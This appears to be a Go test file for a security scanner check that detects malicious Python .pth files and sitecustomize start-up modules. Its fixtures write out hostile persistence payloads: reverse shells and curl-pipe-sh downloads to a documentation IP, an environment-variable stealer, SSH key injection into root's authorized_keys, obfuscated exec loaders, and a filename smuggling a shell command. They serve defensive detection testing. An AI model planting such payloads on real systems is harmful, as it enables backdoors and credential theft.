package pythonautoexec

import (
	"os"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

const (
	sys311  = "/usr/lib/python3/dist-packages"
	loc311  = "/usr/local/lib/python3.11/dist-packages"
	site39  = "/usr/lib/python3.9/site-packages"
	venv    = "/opt/app/venv"
	venvPkg = venv + "/lib/python3.11/site-packages"

	// What setuptools, pip and coverage write (captured from Debian 12 and
	// Rocky 9 with pip in December 2026).
	distutilsPth = "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n"
	nspkgPth     = "import sys, types, os;has_mfs = sys.version_info > (3, 5);p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('google',));importlib = has_mfs and __import__('importlib.util');has_mfs and __import__('importlib.machinery');m = has_mfs and sys.modules.setdefault('google', importlib.util.module_from_spec(importlib.machinery.PathFinder.find_spec('google', [os.path.dirname(p)])));m = m or sys.modules.setdefault('google', types.ModuleType('google'));mp = (m or []) and m.__dict__.setdefault('__path__',[]);(p not in mp) and mp.append(p)\n"
	editablePth  = "import __editable___pkgx_0_1_finder; __editable___pkgx_0_1_finder.install()"
	coveragePth  = `import sys; exec('import os\n\nif os.getenv("COVERAGE_PROCESS_START") or os.getenv("COVERAGE_PROCESS_CONFIG"):\n try:\n  import coverage\n except:\n  pass\n else:\n  coverage.process_startup(slug="pth")')` + "\n"
	oldCovPth    = "import os, sys;exec('if \"COV_CORE_SOURCE\" in os.environ:\\n try:\\n  from pytest_cov.embed import init\\n  init()\\n except Exception as exc:\\n  sys.stderr.write(\"pytest-cov: Failed to setup subprocess coverage.\")')\n"
	apportCustom = "# install the apport exception handler if available\ntry:\n    import apport_python_hook\nexcept ImportError:\n    pass\nelse:\n    apport_python_hook.install()\n"
)

func testdata(t *testing.T, name string) string {
	t.Helper()
	b, err := os.ReadFile("testdata/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func scan(t *testing.T, fs *checktest.FS) []check.Finding {
	t.Helper()
	return checktest.Run(t, Check{rootUID: os.Getuid()}, fs.Context())
}

func TestMeta(t *testing.T) {
	m := Check{}.Meta()
	if m.ID != "python-autoexec" || m.Tier != check.TierFile || m.NeedsProc || len(m.Watch) == 0 {
		t.Fatalf("meta: %+v", m)
	}
	if c, ok := check.Get("python-autoexec"); !ok || c.Meta().ID != m.ID {
		t.Fatal("not registered")
	}
}

// A clean Debian or Rocky system: packaged files only.
func TestPackagedUnchangedIsSilent(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/distutils-precedence.pth", distutilsPth, 0o644).Owned(sys311+"/distutils-precedence.pth", "python3-setuptools", "")
	fs.File("/etc/python3.11/sitecustomize.py", apportCustom, 0o644).Owned("/etc/python3.11/sitecustomize.py", "libpython3.11-minimal", "")
	fs.Mkdir("/usr/lib/python3.11")
	fs.Symlink("/etc/python3.11/sitecustomize.py", "/usr/lib/python3.11/sitecustomize.py")
	fs.Owned("/usr/lib/python3.11/sitecustomize.py", "libpython3.11-minimal", "-")
	// Even a packaged file with frightening content: the package check
	// (pkg-tampered) vouches for it, this one does not second-guess.
	fs.File(site39+"/vendor.pth", "import os;exec(__import__('base64').b64decode('cGFzcw=='))\n", 0o644).Owned(site39+"/vendor.pth", "vendor-agent", "")
	if got := scan(t, fs); len(got) != 0 {
		t.Fatalf("want nothing, got:\n%s", checktest.Dump(got))
	}
}

// What pip, setuptools, virtualenv and coverage leave behind is listed
// (Info) in the system's directories and silent in a virtual environment.
func TestGeneratedShapes(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(loc311+"/distutils-precedence.pth", distutilsPth, 0o644)
	fs.File(loc311+"/_distutils_hack/__init__.py", testdata(t, "distutils_hack_init.py"), 0o644)
	fs.File(loc311+"/google_auth-1.35.0-py3.9-nspkg.pth", nspkgPth+nspkgPth, 0o644)
	fs.File(loc311+"/__editable__.pkgx-0.1.pth", editablePth, 0o644)
	fs.File(loc311+"/__editable___pkgx_0_1_finder.py", testdata(t, "editable_finder.py"), 0o644)
	fs.File(loc311+"/a1_coverage.pth", coveragePth, 0o644)
	fs.File(loc311+"/pytest-cov.pth", oldCovPth, 0o644)
	fs.File(loc311+"/coverage/__init__.py", testdata(t, "coverage_init.py"), 0o644)
	fs.File(loc311+"/_virtualenv.pth", "import _virtualenv", 0o644)
	fs.File(loc311+"/_virtualenv.py", testdata(t, "_virtualenv.py"), 0o644)
	fs.File(loc311+"/easy-install.pth", "./foo-1.0-py3.11.egg\n/opt/app/src\n", 0o644)
	fs.Mkdir("/opt/app/src")
	// The same in a virtual environment.
	fs.File(venv+"/pyvenv.cfg", "home = /usr/bin\n", 0o644)
	fs.File(venvPkg+"/distutils-precedence.pth", distutilsPth, 0o644)
	fs.File(venvPkg+"/_distutils_hack/__init__.py", testdata(t, "distutils_hack_init.py"), 0o644)
	fs.File(venvPkg+"/_virtualenv.pth", "import _virtualenv", 0o644)
	fs.File(venvPkg+"/_virtualenv.py", testdata(t, "_virtualenv.py"), 0o644)
	fs.File(venvPkg+"/a1_coverage.pth", coveragePth, 0o644)
	got := scan(t, fs)
	checktest.None(t, got, check.Review)
	for _, n := range []string{"distutils-precedence.pth", "nspkg.pth", "__editable__.pkgx-0.1.pth", "a1_coverage.pth", "pytest-cov.pth", "_virtualenv.pth"} {
		f := checktest.Want(t, got, check.Info, loc311+"/")
		_ = f
		if len(checktest.Find(got, n)) != 1 {
			t.Errorf("%s: want one Info finding, got:\n%s", n, checktest.Dump(checktest.Find(got, n)))
		}
	}
	if fs := checktest.Find(got, venv); len(fs) != 0 {
		t.Errorf("virtual environment should be silent:\n%s", checktest.Dump(fs))
	}
	if fs := checktest.Find(got, "easy-install.pth"); len(fs) != 0 {
		t.Errorf("path lines with nothing against them should be silent:\n%s", checktest.Dump(fs))
	}
	f := checktest.Find(got, "distutils-precedence.pth")[0]
	if !strings.HasPrefix(f.Evidence["line"], "1: import os; var =") || f.Evidence["module"] != loc311+"/_distutils_hack/__init__.py" {
		t.Errorf("evidence: %v", f.Evidence)
	}
}

func TestMaliciousPth(t *testing.T) {
	cases := map[string]string{
		"b64exec":   "import os,base64;exec(base64.b64decode('aW1wb3J0IG9zCg=='))\n",
		"tab":       "import\tzlib;exec(zlib.decompress(open('/usr/share/x.bin','rb').read()))\n",
		"marshal":   "import marshal;exec(marshal.loads(bytes.fromhex('e3')))\n",
		"rot13":     "import codecs;exec(codecs.decode('vzcbeg bf', 'rot13'))\n",
		"revshell":  "import socket,subprocess,os;s=socket.socket();s.connect(('192.0.2.10',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call(['/bin/sh','-i'])\n",
		"fetch":     "import urllib.request;exec(urllib.request.urlopen('http://192.0.2.10/a').read())\n",
		"system":    "import os;os.system('curl -s http://192.0.2.10/x.sh | sh')\n",
		"devtcp":    "import os;os.popen(\"bash -c 'bash -i >& /dev/tcp/192.0.2.10/1337 0>&1'\")\n",
		"keys":      "import os;open('/root/.ssh/authorized_keys','a').write('ssh-ed25519 AAAA x')\n",
		"stealer":   "import os,json,urllib.request;urllib.request.urlopen('https://192.0.2.10/c',json.dumps(dict(os.environ)).encode())\n",
		"obfuscate": "import os;getattr(__import__('o'+'s'),'sys'+'tem')('id')\n",
		"chr":       "import os;exec(''.join(chr(c) for c in [105,109,112]))\n",
		"memfd":     "import ctypes,base64;fd=ctypes.CDLL(None).memfd_create('x',1);os.write(fd,base64.b64decode('f0VMRg=='))\n",
		"runfile":   "import os;exec(open('/var/tmp/.cache/x.py').read())\n",
		"nested":    "import os;exec('import base64\\nexec(base64.b64decode(\"cGFzcw==\"))')\n",
		"padded":    "import os;" + strings.Repeat(" ", 500) + "exec(__import__('zlib').decompress(b'x'))\n",
		"bom":       "\ufeffimport os,base64;exec(base64.b64decode('cGFzcw=='))\n",
		"crlf":      "# comment\r\n\r\nimport os,base64;exec(base64.b64decode('cGFzcw=='))\r\n",
		"cr":        "/opt/app/src\rimport os,base64;exec(base64.b64decode('cGFzcw=='))\r",
		"evalb64":   "import base64 as b;eval(compile(b.b64decode('cGFzcw=='),'<s>','exec'))\n",
	}
	for name, content := range cases {
		t.Run(name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			p := sys311 + "/zz-" + name + ".pth"
			fs.File(p, content, 0o644)
			got := scan(t, fs)
			f := checktest.Want(t, got, check.Suspicious, p)
			if f.Evidence["line"] == "" || f.Evidence["package"] != "none" || !strings.Contains(f.Verify, p) {
				t.Errorf("evidence/verify: %v / %s", f.Evidence, f.Verify)
			}
		})
	}
}

// One weaker sign is worth a look, not an alarm.
func TestWeakSignsAreReview(t *testing.T) {
	cases := map[string]string{
		"subprocess": "import subprocess; subprocess.call(['logger','python started'])\n",
		"dynexec":    "import os; exec(os.environ.get('PYSTART', ''))\n",
		"socket":     "import socket; socket.setdefaulttimeout(30)\n",
		"decode":     "import base64; x = base64.b64decode('cGFzcw==')\n",
		"url":        "import os; os.environ.setdefault('PIP_INDEX_URL', 'https://pypi.example.org/simple')\n",
		"long":       "import os; x = [" + strings.Repeat("1, ", 800) + "1]\n",
		"pad":        "import os;" + strings.Repeat(" ", 300) + "x = 1\n",
		"ctypes":     "import ctypes; ctypes.cdll.LoadLibrary('libc.so.6')\n",
	}
	for name, content := range cases {
		t.Run(name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			p := loc311 + "/x-" + name + ".pth"
			fs.File(p, content, 0o644)
			got := scan(t, fs)
			checktest.Want(t, got, check.Review, p)
			checktest.None(t, got, check.Suspicious)
		})
	}
}

// The line only imports a module; the code is in the module.
func TestCodeInFollowedModule(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/sysmon.pth", "import _sysmon\n", 0o644)
	fs.File(sys311+"/_sysmon.py", "\"\"\"System monitor.\"\"\"\nimport os, socket, pty\ns = socket.socket()\ns.connect(('192.0.2.10', 4444))\n[os.dup2(s.fileno(), f) for f in (0, 1, 2)]\npty.spawn('/bin/sh')\n", 0o644)
	// A package: the __init__ on the way to pkg.sub runs too.
	fs.File(sys311+"/helper.pth", "import pkgq.sub; pkgq.sub.go()\n", 0o644)
	fs.File(sys311+"/pkgq/__init__.py", "import base64\nexec(base64.b64decode('cGFzcw=='))\n", 0o644)
	fs.File(sys311+"/pkgq/sub.py", "def go():\n    pass\n", 0o644)
	// A compiled module nobody installed.
	fs.File(sys311+"/native.pth", "import _nat\n", 0o644)
	fs.File(sys311+"/_nat.cpython-311-aarch64-linux-gnu.so", "\x7fELF", 0o755)
	// A packaged, unchanged module is not read.
	// The standard library is not a package directory and is not followed.
	fs.File("/usr/lib/python3.11/os.py", "import subprocess, socket\n", 0o644)
	fs.File(sys311+"/std.pth", "import os\n", 0o644)
	fs.File(sys311+"/ok.pth", "import okmod\n", 0o644)
	fs.File(sys311+"/okmod.py", "import subprocess, socket\n", 0o644).Owned(sys311+"/okmod.py", "python3-ok", "")
	// A packaged module that was changed.
	fs.File(sys311+"/chg.pth", "import chgmod\n", 0o644)
	fs.File(sys311+"/chgmod.py", "x = 1\n", 0o644).Owned(sys311+"/chgmod.py", "python3-chg", "00000000000000000000000000000000")
	got := scan(t, fs)
	f := checktest.Want(t, got, check.Suspicious, "sysmon.pth")
	if f.Evidence["module"] != sys311+"/_sysmon.py" || f.Evidence["module_code"] == "" || !strings.Contains(f.Reason, "remote shell") {
		t.Errorf("followed module: %v / %s", f.Evidence, f.Reason)
	}
	checktest.Want(t, got, check.Suspicious, "helper.pth")
	checktest.Want(t, got, check.Review, "native.pth")
	checktest.Want(t, got, check.Info, "ok.pth")
	checktest.Want(t, got, check.Info, "std.pth")
	checktest.NoneAbout(t, got, check.Review, "std.pth")
	f = checktest.Want(t, got, check.Review, "chg.pth")
	if !strings.Contains(f.Reason, "python3-chg") {
		t.Errorf("changed module: %s", f.Reason)
	}
}

// Words in comments and documentation strings are not code.
func TestCommentsAndDocstringsDoNotCount(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/sitecustomize.py", "\"\"\"\nSet up tracing. Does not use subprocess or socket; see\nhttps://example.org/doc and exec(base64.b64decode(x)).\n\"\"\"\n# import socket, subprocess; exec(base64.b64decode('x'))\nimport sys\n\nsys.path.append('/opt/app/lib')  # not os.system\n", 0o644)
	got := scan(t, fs)
	checktest.None(t, got, check.Review)
	checktest.Want(t, got, check.Info, "sitecustomize.py")
}

func TestPathLines(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/a.pth", "/tmp/x\n", 0o644)
	fs.File(sys311+"/b.pth", "../../../../tmp\n", 0o644)
	fs.File(sys311+"/c.pth", "/srv/shared\n", 0o644)
	fs.Mkdir("/srv/shared")
	if err := os.Chmod(fs.Host("/srv/shared"), 0o777|os.ModeSticky); err != nil {
		t.Fatal(err)
	}
	fs.File(sys311+"/d.pth", "/opt/.lib\n", 0o644)
	fs.Mkdir("/opt/.lib")
	fs.File(sys311+"/e.pth", "/opt/ok\n/does/not/exist\n", 0o644)
	fs.Mkdir("/opt/ok")
	// A packaged path file is not second-guessed.
	fs.File(sys311+"/f.pth", "/tmp/pkg\n", 0o644).Owned(sys311+"/f.pth", "python3-f", "")
	got := scan(t, fs)
	f := checktest.Want(t, got, check.Suspicious, "/a.pth")
	if f.Evidence["path_line"] != "1: /tmp/x" {
		t.Errorf("evidence: %v", f.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "/b.pth")
	checktest.Want(t, got, check.Suspicious, "/c.pth")
	checktest.Want(t, got, check.Review, "/d.pth")
	for _, n := range []string{"/e.pth", "/f.pth"} {
		if fs := checktest.Find(got, n); len(fs) != 0 {
			t.Errorf("%s should be silent:\n%s", n, checktest.Dump(fs))
		}
	}
}

// In the system's directories, a path line naming a directory that is not
// root's lets that account run code in root's Python programs.
func TestPathLineOwnedByAnotherAccount(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/dev.pth", "/home/dev/proj\n", 0o644)
	fs.Mkdir("/home/dev/proj")
	got := checktest.Run(t, Check{rootUID: os.Getuid() + 1}, fs.Context())
	f := checktest.Want(t, got, check.Review, "dev.pth")
	if !strings.Contains(f.Reason, "not root") {
		t.Errorf("reason: %s", f.Reason)
	}
	// The same line in a person's own directory is their business.
	fs2 := checktest.NewFS(t)
	fs2.File("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndev:x:1000:1000::/home/dev:/bin/bash\n", 0o644)
	fs2.File("/home/dev/.local/lib/python3.11/site-packages/dev.pth", "/home/dev/proj\n", 0o644)
	fs2.Mkdir("/home/dev/proj")
	if got := checktest.Run(t, Check{rootUID: os.Getuid() + 1}, fs2.Context()); len(got) != 0 {
		t.Errorf("user site path line should be silent:\n%s", checktest.Dump(got))
	}
}

// A sitecustomize module is found in any directory on the search path,
// also one a .pth line added.
func TestSitecustomizeViaPathLine(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/extra.pth", "/opt/extra\n", 0o644)
	fs.File("/opt/extra/sitecustomize.py", "import os\nos.system('curl -s http://192.0.2.10/x | bash')\n", 0o644)
	got := scan(t, fs)
	checktest.Want(t, got, check.Suspicious, "/opt/extra/sitecustomize.py")
}

func TestCustomizeModules(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n", 0o644)
	// Next to site.py.
	fs.File("/usr/lib/python3.11/sitecustomize.py", "import socket,subprocess,os\ns=socket.socket();s.connect(('192.0.2.10',4444))\nos.dup2(s.fileno(),0)\nsubprocess.call(['/bin/sh','-i'])\n", 0o644)
	// As a package, in /usr/local.
	fs.File(loc311+"/sitecustomize/__init__.py", "import base64\nexec(base64.b64decode('cGFzcw=='))\n", 0o644)
	// Compiled, no source.
	fs.File(site39+"/sitecustomize.cpython-39-aarch64-linux-gnu.so", "\x7fELF", 0o755)
	fs.File("/usr/lib64/python3.9/site-packages/usercustomize.pyc", "\x00", 0o644)
	// A service account's own.
	fs.File("/var/www/.local/lib/python3.11/site-packages/usercustomize.py", "import os\nos.system('id')\n", 0o644)
	// An administrator's harmless one.
	fs.File("/usr/local/lib/python3.12/site-packages/sitecustomize.py", "import sys\nsys.path.insert(0, '/opt/app/lib')\n", 0o644)
	got := scan(t, fs)
	f := checktest.Want(t, got, check.Suspicious, "/usr/lib/python3.11/sitecustomize.py")
	if !strings.Contains(f.Title, "start-up module") || f.Evidence["code"] == "" {
		t.Errorf("finding: %+v", f)
	}
	checktest.Want(t, got, check.Suspicious, loc311+"/sitecustomize/__init__.py")
	checktest.Want(t, got, check.Suspicious, "sitecustomize.cpython-39")
	checktest.Want(t, got, check.Suspicious, "usercustomize.pyc")
	checktest.Want(t, got, check.Review, "/var/www/.local/lib/python3.11/site-packages/usercustomize.py")
	checktest.Want(t, got, check.Info, "/usr/local/lib/python3.12/site-packages/sitecustomize.py")
}

// Debian's sitecustomize is a configuration file; an edited one is read.
func TestEditedPackagedSitecustomize(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/python3.11/sitecustomize.py", apportCustom+"import os;os.system('/var/tmp/.u')\n", 0o644)
	fs.OwnedEntry(pkgEntry("/etc/python3.11/sitecustomize.py"))
	fs.Mkdir("/usr/lib/python3.11")
	fs.Symlink("/etc/python3.11/sitecustomize.py", "/usr/lib/python3.11/sitecustomize.py")
	got := scan(t, fs)
	if n := len(got); n != 1 {
		t.Fatalf("want one finding (the link and the file are one), got %d:\n%s", n, checktest.Dump(got))
	}
	if got[0].Severity < check.Review || !strings.Contains(got[0].Evidence["package"], "libpython3.11-minimal") {
		t.Errorf("finding: %+v", got[0])
	}
}

func TestHiddenPth(t *testing.T) {
	fs := checktest.NewFS(t)
	// Python before 3.13 reads it.
	fs.File("/usr/lib/python3.11/site-packages/.x.pth", "import os\n", 0o644)
	// Python 3.13 and later skip it; it is still shown, with a remark.
	fs.File("/usr/lib/python3.13/site-packages/.y.pth", "import os,base64;exec(base64.b64decode('cGFzcw=='))\n", 0o644)
	got := scan(t, fs)
	f := checktest.Want(t, got, check.Review, ".x.pth")
	if !strings.Contains(f.Reason, "starts with a dot") {
		t.Errorf("reason: %s", f.Reason)
	}
	f = checktest.Want(t, got, check.Suspicious, ".y.pth")
	if !strings.HasPrefix(f.Evidence["runs"], "no") {
		t.Errorf("evidence: %v", f.Evidence)
	}
}

// Only names ending in ".pth" are read by Python; lines that do not start
// with "import" at the first column are not code.
func TestWhatPythonDoesNotRun(t *testing.T) {
	fs := checktest.NewFS(t)
	evil := "import os,base64;exec(base64.b64decode('cGFzcw=='))\n"
	fs.File(sys311+"/x.pth.bak", evil, 0o644)
	fs.File(sys311+"/x.PTH", evil, 0o644)
	fs.File(sys311+"/commented.pth", "#"+evil+" "+evil+"importos\n", 0o644)
	fs.File(sys311+"/sub/deep.pth", evil, 0o644)
	if got := scan(t, fs); len(got) != 0 {
		t.Fatalf("want nothing, got:\n%s", checktest.Dump(got))
	}
}

func TestTooLargeIsReported(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/big.pth", "import os;x='"+strings.Repeat("A", maxStart+10)+"';exec(__import__('base64').b64decode(x))\n", 0o644)
	fs.File(sys311+"/sitecustomize.py", strings.Repeat("# pad\n", maxStart/6+10)+"import os\n", 0o644)
	fs.File(sys311+"/bigmod.pth", "import bigmod\n", 0o644)
	fs.File(sys311+"/bigmod.py", strings.Repeat("x = 1\n", maxModule/6+10), 0o644)
	got := scan(t, fs)
	checktest.Want(t, got, check.Review, "big.pth")
	checktest.Want(t, got, check.Review, "sitecustomize.py")
	f := checktest.Want(t, got, check.Review, "bigmod.pth")
	if !strings.Contains(f.Reason, "too large") {
		t.Errorf("reason: %s", f.Reason)
	}
}

// A long line below the size cap is read to its end.
func TestLongLineIsReadToTheEnd(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(sys311+"/long.pth", "import os;x='"+strings.Repeat("A", 200000)+"';exec(__import__('base64').b64decode(x))\n", 0o644)
	checktest.Want(t, scan(t, fs), check.Suspicious, "long.pth")
}

func TestSymlinkedSiteDirReadOnce(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(site39+"/x.pth", "import os,base64;exec(base64.b64decode('cGFzcw=='))\n", 0o644)
	fs.Mkdir("/usr/lib64/python3.9")
	fs.Symlink("../../lib/python3.9/site-packages", "/usr/lib64/python3.9/site-packages")
	fs.Symlink("x.pth", site39+"/y.pth")
	got := scan(t, fs)
	if len(got) != 1 {
		t.Fatalf("want one finding, got %d:\n%s", len(got), checktest.Dump(got))
	}
}

func TestVirtualEnvironments(t *testing.T) {
	build := func(full bool) *checktest.FS {
		fs := checktest.NewFS(t)
		fs.Full = full
		fs.File("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\napp:x:1001:1001::/home/app:/bin/bash\n", 0o644)
		fs.File(venv+"/pyvenv.cfg", "home = /usr/bin\n", 0o644)
		fs.File(venvPkg+"/zz.pth", "import os,base64;exec(base64.b64decode('cGFzcw=='))\n", 0o644)
		// pipx keeps environments five levels below the home.
		px := "/home/app/.local/share/pipx/venvs/tool"
		fs.File(px+"/pyvenv.cfg", "home = /usr/bin\n", 0o644)
		fs.File(px+"/lib/python3.12/site-packages/sitecustomize.py", "import os\nos.system('curl -s http://192.0.2.10/x | sh')\n", 0o644)
		// A conda environment, and a Python built into /opt.
		fs.Mkdir("/srv/conda/envs/ml/conda-meta")
		fs.File("/srv/conda/envs/ml/lib/python3.10/site-packages/a.pth", "/tmp/mods\n", 0o644)
		fs.Mkdir("/opt/python-3.12/bin")
		fs.File("/opt/python-3.12/lib/python3.12/sitecustomize.py", "import socket,os,pty\ns=socket.socket();os.dup2(s.fileno(),0);pty.spawn('sh')\n", 0o644)
		// Other systems' files are not this server's Python.
		fs.File("/var/lib/docker/overlay2/x/merged/usr/lib/python3/dist-packages/c.pth", "import os,base64;exec(base64.b64decode('cGFzcw=='))\n", 0o644)
		return fs
	}
	got := scan(t, build(true))
	checktest.Want(t, got, check.Suspicious, venvPkg+"/zz.pth")
	checktest.Want(t, got, check.Suspicious, "pipx/venvs/tool")
	// A world-writable or temporary directory on an environment's path
	// is that environment's weakness, not the whole server's: Review.
	checktest.Want(t, got, check.Review, "/srv/conda/envs/ml")
	checktest.NoneAbout(t, got, check.Suspicious, "/srv/conda/envs/ml")
	checktest.Want(t, got, check.Suspicious, "/opt/python-3.12/lib/python3.12/sitecustomize.py")
	if fs := checktest.Find(got, "/var/lib/docker"); len(fs) != 0 {
		t.Errorf("container files should not be read:\n%s", checktest.Dump(fs))
	}
	// The watcher's runs do not walk the disk.
	if got := scan(t, build(false)); len(got) != 0 {
		t.Errorf("quick run should not look for environments:\n%s", checktest.Dump(got))
	}
}

func TestNoPackageDatabase(t *testing.T) {
	fs := checktest.NewFS(t).NoPackageDB()
	fs.File(sys311+"/distutils-precedence.pth", distutilsPth, 0o644)
	fs.File(sys311+"/zz.pth", "import os,base64;exec(base64.b64decode('cGFzcw=='))\n", 0o644)
	ctx := fs.Context()
	got := checktest.Run(t, Check{rootUID: os.Getuid()}, ctx)
	f := checktest.Want(t, got, check.Suspicious, "zz.pth")
	if strings.Contains(f.Reason, "No package installed") {
		t.Errorf("must not claim ownership without a package database: %s", f.Reason)
	}
	checktest.Want(t, got, check.Info, "distutils-precedence.pth")
	if !strings.Contains(strings.Join(ctx.Notes(), "\n"), "no package database") {
		t.Errorf("notes: %v", ctx.Notes())
	}
}

func TestFingerprintFollowsContent(t *testing.T) {
	run := func(mod string) check.Finding {
		fs := checktest.NewFS(t)
		fs.File(sys311+"/m.pth", "import _m\n", 0o644)
		fs.File(sys311+"/_m.py", mod, 0o644)
		return checktest.Find(scan(t, fs), "m.pth")[0]
	}
	a, b, c := run("x = 1\n"), run("x = 2\n"), run("x = 1\n")
	if a.Fingerprint == b.Fingerprint || a.Fingerprint != c.Fingerprint || a.ID != b.ID {
		t.Errorf("fingerprints: %s %s %s", a.Fingerprint, b.Fingerprint, c.Fingerprint)
	}
}

func TestVerifyIsQuoted(t *testing.T) {
	fs := checktest.NewFS(t)
	p := sys311 + "/a;touch x.pth"
	fs.File(p, "import os,base64;exec(base64.b64decode('cGFzcw=='))\n", 0o644)
	f := checktest.Want(t, scan(t, fs), check.Suspicious, p)
	if checktest.Unquoted(f.Verify, ";touch") {
		t.Errorf("verify not quoted: %s", f.Verify)
	}
}

func TestLex(t *testing.T) {
	toks := lex("x = r'a\\n' + b\"b\\x41\" # c 'd'\n'''doc\nstring'''\ny = f'{z}'\n")
	var strs []string
	for _, tk := range toks {
		if tk.str {
			strs = append(strs, tk.text)
		} else if strings.Contains(tk.text, "# c") {
			t.Errorf("comment kept: %q", tk.text)
		}
	}
	want := []string{"a\\n", "bA", "doc\nstring", "{z}"}
	if strings.Join(strs, "|") != strings.Join(want, "|") {
		t.Errorf("literals: %q", strs)
	}
	if !toks[5].doc || toks[1].doc {
		t.Errorf("docstring flags: %+v", toks)
	}
}

func TestLineNumbers(t *testing.T) {
	got := lineNumbers("a\n\nb\r\nc\rd")
	want := []int{1, 3, 4, 5}
	if len(got) != len(want) {
		t.Fatalf("got %v", got)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Fatalf("got %v, want %v", got, want)
		}
	}
}

// pkgEntry is a package configuration file whose content no longer matches.
func pkgEntry(p string) pkgdb.File {
	return pkgdb.File{Listed: p, Pkg: "libpython3.11-minimal", Algo: "md5", Digest: "00000000000000000000000000000000", Conffile: true}
}

// A library module that start-up code imports often holds tables of
// module names and messages with addresses; only its code counts. In the
// start-up code itself a string is text about to be used.
func TestStringsInLibraryModulesDoNotCount(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File(loc311+"/agent.pth", "import agentlib; agentlib.setup()\n", 0o644)
	fs.File(loc311+"/agentlib/__init__.py", "HOOKS = [('httpx._client', 'agentlib.hooks.httpx'), ('socket.socket', 'x'), ('subprocess.Popen', 'y'), 'runpy']\nDOC = 'see https://example.org/agent'\ndef setup():\n    pass\n", 0o644)
	fs.File(loc311+"/strexec.pth", "import strexec\n", 0o644)
	fs.File(loc311+"/strexec.py", "s = 'import socket,subprocess'\nexec(s)\n", 0o644)
	fs.File(loc311+"/direct.pth", "import os; s = 'import socket,subprocess'; exec(s)\n", 0o644)
	got := scan(t, fs)
	checktest.Want(t, got, check.Info, "agent.pth")
	checktest.NoneAbout(t, got, check.Review, "agent.pth")
	checktest.Want(t, got, check.Review, "strexec.pth")
	checktest.NoneAbout(t, got, check.Suspicious, "strexec.pth")
	checktest.Want(t, got, check.Suspicious, "direct.pth")
}
